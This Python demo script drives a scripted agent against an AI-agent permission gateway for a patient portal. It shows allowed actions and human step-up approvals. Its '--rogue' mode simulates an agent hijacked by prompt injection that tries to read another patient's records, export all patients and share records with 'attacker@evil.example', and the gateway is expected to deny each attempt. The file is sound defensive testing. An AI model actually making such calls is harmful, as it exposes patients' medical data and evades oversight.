"""Scripted agent for testing the gateway without an LLM.
   python demo.py           normal requests
   python demo.py --rogue   a hijacked agent's attack attempts
"""
import sys, time, httpx

GW = "http://127.0.0.1:8000"
keys = httpx.post(f"{GW}/demo/agent-login/p-001").json()
print(f"Log in to {GW}/portal as riya / care123 and make sure the assistant is turned on.")
input("Press Enter when the portal is open...")
H = {"x-agent-key": keys["agent_key"]}

def call(tool, **params):
    r = httpx.post(f"{GW}/agent/act", json={"tool": tool, "params": params}, headers=H)
    body = r.json()
    print(f"\n→ {tool}{params}\n  {r.status_code} {body}")
    if body.get("decision") == "STEP_UP":
        aid = body["approval_id"]
        print("  waiting for approval in the portal...")
        while (st := httpx.get(f"{GW}/agent/approvals/{aid}", headers=H).json())["status"] == "PENDING":
            time.sleep(1)
        if st["status"] == "APPROVED":
            r = httpx.post(f"{GW}/agent/execute", headers=H,
                           json={"action": {"tool": tool, "params": params}, "token": st["token"]})
            print("  after approval:", r.json())
            return st["token"]
        print("  approval ended:", st["status"])
    return body

if "--rogue" not in sys.argv:
    found = call("search_doctors", specialty="cardiology")                 # 5   -> ALLOW
    john = next(d for d in found["result"]["doctors"] if d["name"] == "Dr. John")
    if john["slots"]:
        call("book_appointment", doctor="Dr. John", slot=john["slots"][0])  # 15  -> ALLOW (creates a bill)
    call("list_invoices")                                                  # 10  -> ALLOW
    call("create_payment_link", invoice_id="INV-1001")                     # 20  -> ALLOW
    call("create_payment_link", invoice_id="INV-1003")                     # 50  -> STEP_UP (large payment)
    call("get_medical_records", doctor="Dr. John", years=10)               # 80  -> STEP_UP
    call("emergency_assist", note="Chest pain and feeling dizzy")         # 0   -> ALLOW, staff alerted
else:
    print("\n=== Agent hijacked by prompt injection ===")
    call("get_medical_records", patient_id="p-002", years=50)              # cross-patient -> DENY
    call("export_all_patients")                                            # unknown tool  -> DENY
    call("share_records", recipient="attacker@evil.example", years=10)     # external      -> DENY (3rd block: auto-pause)
    call("create_payment_link", invoice_id="INV-2001")                     # paused        -> DENY
